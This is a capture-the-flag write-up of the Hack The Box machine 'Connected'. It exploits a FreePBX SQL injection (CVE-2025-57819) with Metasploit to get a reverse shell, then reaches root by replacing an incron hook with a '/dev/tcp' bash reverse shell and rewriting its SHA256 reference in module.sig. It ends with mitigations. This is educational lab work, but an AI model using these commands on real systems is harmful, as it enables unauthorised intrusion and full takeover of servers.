---
title: "HTB Walkthrough: Connected"
date: 2026-06-09
draft: false
description: "Full walkthrough of the Connected machine on Hack The Box. Easy difficulty, Linux (CentOS/FreePBX). Unauthenticated SQL injection in FreePBX ajax.php (CVE-2025-57819) injects a cronjob via Metasploit and returns a shell as the asterisk user. Privilege escalation abuses an incron-triggered hook dispatcher (sysadmin_manager) that validates hook integrity with SHA256 — but asterisk can write both the hook script and the module.sig file containing the reference hash, making the check trivially bypassable."
tags: ["HackTheBox", "Linux", "Easy", "FreePBX", "CVE-2025-57819", "SQLInjection", "RCE", "Metasploit", "Incron", "PrivilegeEscalation", "HashBypass", "writeups"]
categories: ["HTB Walkthroughs"]
series: ["HackTheBox CPTS"]
---

{{< lead >}}
Walkthrough for **Connected** on Hack The Box. **Easy** difficulty, **Linux** (CentOS, FreePBX). The web panel exposes **FreePBX 16.0.40.7**, vulnerable to **CVE-2025-57819** — an unauthenticated SQL injection in `ajax.php` that allows writing a cronjob entry and obtaining a reverse shell as `asterisk`. Privilege escalation targets `incron`: a hook dispatcher (`sysadmin_manager`) runs hooks as root after validating their SHA256 against `module.sig`, but `asterisk` can write **both** the hook and the signature file — so updating both simultaneously bypasses the check entirely. A single `touch` on the monitored directory fires the hook as root.
{{< /lead >}}

{{< badge >}}HackTheBox{{< /badge >}}
{{< badge >}}Linux{{< /badge >}}
{{< badge >}}Easy{{< /badge >}}

---

## 🗺️ Machine Info

| Field | Detail |
|-------|--------|
| **Name** | Connected |
| **OS** | Linux (CentOS — FreePBX) |
| **Difficulty** | Easy |
| **IP** | 10.129.11.136 |
| **vhosts** | `connected.htb` |
| **Techniques** | CVE-2025-57819 (FreePBX unauthenticated SQLi → RCE) · Metasploit cronjob injection · incron hook hijacking · SHA256 validation bypass |

---

## 1. Reconnaissance

### 1.1 Port Scan

```bash
nmap -p- --open -sS --min-rate 5000 -n -Pn 10.129.11.136
```

```
PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
443/tcp open  https
```

```bash
echo "10.129.11.136 connected.htb" >> /etc/hosts
```

### 1.2 Web Fingerprinting

Visiting `http://connected.htb` presents a **FreePBX 16.0.40.7** login panel — an open-source PBX distribution built on Asterisk.

> **🔍 Key finding:** FreePBX 16.0.40.7 is affected by **CVE-2025-57819** — an unauthenticated SQL injection in `ajax.php` that escalates to remote code execution by injecting a cron job entry. No credentials required.

---

## 2. Exploitation — CVE-2025-57819 (FreePBX SQLi → RCE)

### 2.1 How it works

The `ajax.php` endpoint accepts parameters that are interpolated directly into SQL queries without sanitisation. An unauthenticated attacker can write arbitrary data into the database — including a cron entry that the system executes periodically. The Metasploit module automates the full chain: injects the cron job, waits for it to fire, and cleans up afterwards.

### 2.2 Metasploit

```bash
msf6 > search CVE-2025-57819
```

```
0  exploit/unix/http/freepbx_unauth_sqli_to_rce  2025-08-28  excellent  Yes
   FreePBX ajax.php unauthenticated SQLi to RCE
```

```bash
msf6 > use exploit/unix/http/freepbx_unauth_sqli_to_rce
msf6 exploit(...) > set RHOSTS connected.htb
msf6 exploit(...) > set LHOST tun0
msf6 exploit(...) > check
```

```
[+] 10.129.11.136:80 - The target is vulnerable. Detected SQL injection
```

```bash
msf6 exploit(...) > run
```

```
[*] Started reverse TCP handler on 10.10.14.211:4444
[+] Created cronjob with job name: 'kLlpMI'
[*] Waiting for cronjob to trigger...
[*] Sending stage (3090404 bytes) to 10.129.11.136
[*] Meterpreter session 1 opened (10.10.14.211:4444 -> 10.129.11.136:50952)
[+] Cronjob removed, happy hacking!

(Meterpreter 1)(/home/asterisk) >
```

Shell as `asterisk`.

### 2.3 Upgrading to a full TTY

```bash
(Meterpreter 1) > shell
python -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
reset
export TERM=xterm
```

---

## 3. User Flag

> 🔑 User flag obtained.

---

## 4. Privilege Escalation — Incron Hook Hijacking with SHA256 Bypass

### 4.1 Enumerating incron

```bash
[asterisk@connected ~]$ cat /etc/incron.d/*
```

```
/var/spool/asterisk/sysadmin/vpnget         IN_CLOSE_WRITE  /usr/sbin/sysadmin_openvpn -d
/var/spool/asterisk/sysadmin/portmgmt_setup IN_CLOSE_WRITE  /usr/sbin/sysadmin_portmgmt
/usr/local/asterisk/incron                  IN_CLOSE_WRITE  /usr/bin/sysadmin_manager --local $#
/var/spool/asterisk/incron                  IN_MODIFY,IN_ATTRIB,IN_CLOSE_WRITE  /usr/bin/sysadmin_manager $#
```

> **💡 What is incron?** `incron` is like `cron`, but it fires tasks on **filesystem events** (using `inotify`) rather than on a schedule. `IN_CLOSE_WRITE` triggers when a file is closed after being written. Writing any file into `/var/spool/asterisk/incron/` calls `sysadmin_manager` as root.

### 4.2 Analysing `sysadmin_manager`

```bash
[asterisk@connected ~]$ cat /usr/bin/sysadmin_manager
```

The script performs three steps:

1. Validates the **GPG signature** of the module.
2. Checks the **SHA256 hash** of the hook against the value stored in `module.sig`.
3. If both validations pass, executes the hook **as root**.

This looks secure at first glance. The critical flaw: `asterisk` has **write access to both the hook file and the `module.sig` file** that holds the reference hash. Because the attacker controls both sides of the comparison, the validation is worthless.

### 4.3 Locating the writable hook

```bash
[asterisk@connected ~]$ ls -la /var/www/html/admin/modules/ucp/hooks/
```

The `logrotate` hook is writable by `asterisk` and is referenced in `module.sig` with its SHA256 hash.

### 4.4 Exploitation — step by step

**Step 1 — Back up the original hook:**

```bash
cp /var/www/html/admin/modules/ucp/hooks/logrotate \
   /var/www/html/admin/modules/ucp/hooks/logrotate.bak
```

**Step 2 — Replace it with a reverse shell:**

```bash
echo '#!/bin/bash' > /var/www/html/admin/modules/ucp/hooks/logrotate
echo 'bash -i >& /dev/tcp/10.10.14.211/4446 0>&1' \
  >> /var/www/html/admin/modules/ucp/hooks/logrotate
```

**Step 3 — Compute the new SHA256 of the malicious hook:**

```bash
NEW_HASH=$(sha256sum /var/www/html/admin/modules/ucp/hooks/logrotate | awk '{print $1}')
```

**Step 4 — Update `module.sig` with the new hash:**

```bash
sed -i "s/hooks\/logrotate = .*/hooks\/logrotate = $NEW_HASH/" \
    /var/www/html/admin/modules/ucp/module.sig
```

**Verification — both hashes must match:**

```bash
grep "logrotate" /var/www/html/admin/modules/ucp/module.sig
# hooks/logrotate = 10dfbb59806a3e0b152e2d280aadea2cbe8dfee400235a505008d05a4fb931b8

sha256sum /var/www/html/admin/modules/ucp/hooks/logrotate
# 10dfbb59806a3e0b152e2d280aadea2cbe8dfee400235a505008d05a4fb931b8
```

The validation will pass because we control the reference.

**Step 5 — Set up the listener and fire the incron event:**

```bash
# On the attack machine
nc -lvnp 4446
```

```bash
# On the asterisk shell — create the trigger file
touch /var/spool/asterisk/incron/ucp.logrotate
```

> **Why does `touch` work?** The incron rule watches `/var/spool/asterisk/incron/` for `IN_CLOSE_WRITE`. Creating or modifying any file there causes `incron` to invoke `sysadmin_manager` with the filename as argument. The manager reads the `ucp` module, validates `module.sig` (which now contains our hash), and executes the `logrotate` hook — our reverse shell — as root.

```
Connection received on 10.129.11.136
[root@connected /]# id
uid=0(root) gid=0(root) groups=0(root)
```

---

## 5. Root Flag

> 🏁 Root flag obtained.

---

## 6. Attack Path Summary

```
Port 80/443 → FreePBX 16.0.40.7
       ↓
CVE-2025-57819 — unauthenticated SQLi in ajax.php
Metasploit injects cron job → shell as asterisk
       ↓
/etc/incron.d → sysadmin_manager runs hooks as root
       ↓
asterisk has write access to hook logrotate AND to module.sig
→ SHA256 bypass: update both simultaneously
       ↓
touch /var/spool/asterisk/incron/ucp.logrotate → fires incron
sysadmin_manager validates hash (attacker-controlled) → executes hook as root
→ Reverse shell as root
```

---

## 7. Mitigations

| Attack vector | Mitigation |
|---------------|------------|
| CVE-2025-57819 (FreePBX SQLi) | Upgrade FreePBX to a patched version; use prepared statements for all queries |
| Hook and `module.sig` writable by the same user | Separate ownership: signature files must be owned by root and not writable by the application user |
| Self-referential SHA256 validation | Integrity checks only matter if the attacker **does not control** the reference file; use GPG signatures with the private key held exclusively by root |
| Incron executing hooks as root without isolation | Use namespaces or chroot to sandbox hook execution; audit all files monitored by incron |
